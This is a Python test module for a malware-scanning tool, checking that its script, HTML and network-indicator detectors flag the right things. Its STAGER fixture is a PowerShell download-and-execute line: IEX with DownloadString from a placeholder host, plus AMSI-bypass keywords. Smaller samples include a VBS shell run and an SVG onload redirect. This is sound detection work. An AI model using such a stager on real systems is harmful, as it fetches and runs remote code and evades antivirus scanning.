"""SCR/HTM/STR regressions from docs/review/ANALYST_REVIEW.md (ANL-03, 07, 08, 15, 19, 23)."""

from __future__ import annotations

from tests.checks.scr._wp4 import check_outcome, text_ctx

from malscope.analyzers.builtin import analyze_bytes
from malscope.analyzers.typedetect.script_lang import score_script
from malscope.checks.htm import _patterns as hp
from malscope.checks.htm import htm_009_executable_link as h9
from malscope.checks.scr import scr_003_dynamic_exec as s003
from malscope.checks.scr import scr_005_download_execute as s005
from malscope.checks.scr import scr_011_string_obfuscation as s011
from malscope.checks.str import _patterns as sp
from malscope.checks.str import str_001_network_iocs as st1
from malscope.core.enums import EvidenceKind
from malscope.core.enums import Severity as Sev
from malscope.core.filetypes import FileType as T
from malscope.core.modelkeys import HTML, SCRIPT
from malscope.core.parsed import HtmlModel, ScriptModel

STAGER = (
    "$k = @('AmsiUtils','amsiInitFailed')\n"
    "IEX (New-Object Net.WebClient).DownloadString('http://payload.example.invalid/x')\n"
)


def _text_script(text: str):  # type: ignore[no-untyped-def]
    model = ScriptModel(
        language=T.TEXT,
        raw_text=text,
        normalized_text=text,
        line_count=text.count("\n") + 1,
        language_confidence="low",
    )
    return text_ctx(T.TEXT, text, extra={SCRIPT: model})


def test_anl03_extension_hint_bonus() -> None:
    assert score_script(STAGER, ".ps1")[0] is T.PS1
    assert score_script(STAGER, None)[0] is None  # 2 indicators only
    assert score_script("hello world\n", ".ps1")[0] is None  # no indicator, no bonus


def test_anl03_language_independent_subset_runs_on_text() -> None:
    spec = s005.scr_download_execute.__malscope_spec__  # type: ignore[attr-defined]
    assert T.TEXT in spec.types
    check_outcome(s005.scr_download_execute, _text_script(STAGER), Sev.CRITICAL)


def test_anl03_settimeout_with_function_is_not_dynamic_code() -> None:
    js = "t=setTimeout(function(){f.apply(c,a)},w);setInterval(tick, 5)"
    check_outcome(s003.scr_dynamic_exec, text_ctx(T.JS, js), None)
    check_outcome(s003.scr_dynamic_exec, text_ctx(T.JS, "setTimeout('alert(1)', 5)"), Sev.MEDIUM)


def test_anl07_canonical_cmdlet_spelling_is_not_mixed_case() -> None:
    for word in ("Invoke-WebRequest", "invoke-webrequest", "FromBase64String", "START-PROCESS"):
        assert s011.case_deviation(word) < s011.MIN_CASE_DEVIATION, word
    assert s011.case_deviation("iNvOkE-wEbReQuEsT") >= s011.MIN_CASE_DEVIATION
    benign = "Invoke-WebRequest -Uri $u -OutFile $f\nStart-Process msiexec.exe\n"
    check_outcome(s011.scr_string_obfuscation, text_ctx(T.PS1, benign), None)


def test_anl15_code_matches_are_static_code() -> None:
    out = check_outcome(s005.scr_download_execute, text_ctx(T.PS1, STAGER), Sev.CRITICAL)
    assert {e.kind for e in out.drafts[0].evidence} == {EvidenceKind.STATIC_CODE}


def _html(nav: tuple[tuple[str, str, bool], ...]) -> HtmlModel:
    return HtmlModel(
        title=None,
        scripts=(),
        forms=(),
        meta_refresh=(),
        links=tuple(u for _, u, _ in nav),
        event_handlers=(),
        large_literals=(),
        nav_links=nav,
    )


def test_anl08_page_resources_are_not_download_links() -> None:
    cdn = (("a", "https://cdn.example.invalid/jquery-3.7.1.min.js", False),)
    check_outcome(h9.htm_executable_link, text_ctx(T.HTML, "", extra={HTML: _html(cdn)}), None)
    dl = (("a", "https://cdn.example.invalid/payload.js", True),)
    check_outcome(h9.htm_executable_link, text_ctx(T.HTML, "", extra={HTML: _html(dl)}), Sev.MEDIUM)


def test_anl08_analyzer_collects_only_navigation_targets() -> None:
    page = (
        b'<html><script src="https://cdn.example.invalid/a.js"></script>'
        b'<link href="https://cdn.example.invalid/s.css"><img src="https://x.invalid/i.png">'
        b'<a href="https://dl.example.invalid/setup.msi">get</a>'
        b'<form action="https://x.invalid/post"></form></html>'
    )
    model = analyze_bytes(HTML, page)
    assert [(t, u) for t, u, _ in model.nav_links] == [
        ("a", "https://dl.example.invalid/setup.msi"),
        ("form", "https://x.invalid/post"),
    ]


def test_anl19_member_access_is_not_a_domain() -> None:
    vbs = 'Set sh = CreateObject("WScript.Shell")\nsh.run "notepad", 0\nu = "evil.example.run"\n'
    out = st1.str_network_iocs(text_ctx(T.VBS, vbs))
    values = {e.value for d in out.drafts for e in d.evidence}
    assert "sh.run" not in values and "evil.example.run" in values
    # plain text keeps bare domains
    out = st1.str_network_iocs(text_ctx(T.TEXT, "see portal.example.run for details"))
    assert {e.value for d in out.drafts for e in d.evidence} == {"portal.example.run"}


def test_anl23_unc_value_stops_before_utf16_block_size() -> None:
    hits = [m.group(0) for m in sp.UNC.regex.finditer("\\\\203.0.113.10\\icons\\pdf.ico`")]
    assert hits == ["\\\\203.0.113.10\\icons\\pdf.ico"]


def test_anl23_redirect_value_stops_at_attribute_quote() -> None:
    svg = "<svg onload=\"window.location='https://x.invalid/p'\"><script>var m = 1;</script>"
    m = hp.REDIRECTS["HTM_RED_LOCATION"].search(svg)
    assert m is not None and m.group(0) == "window.location='https://x.invalid/p'"
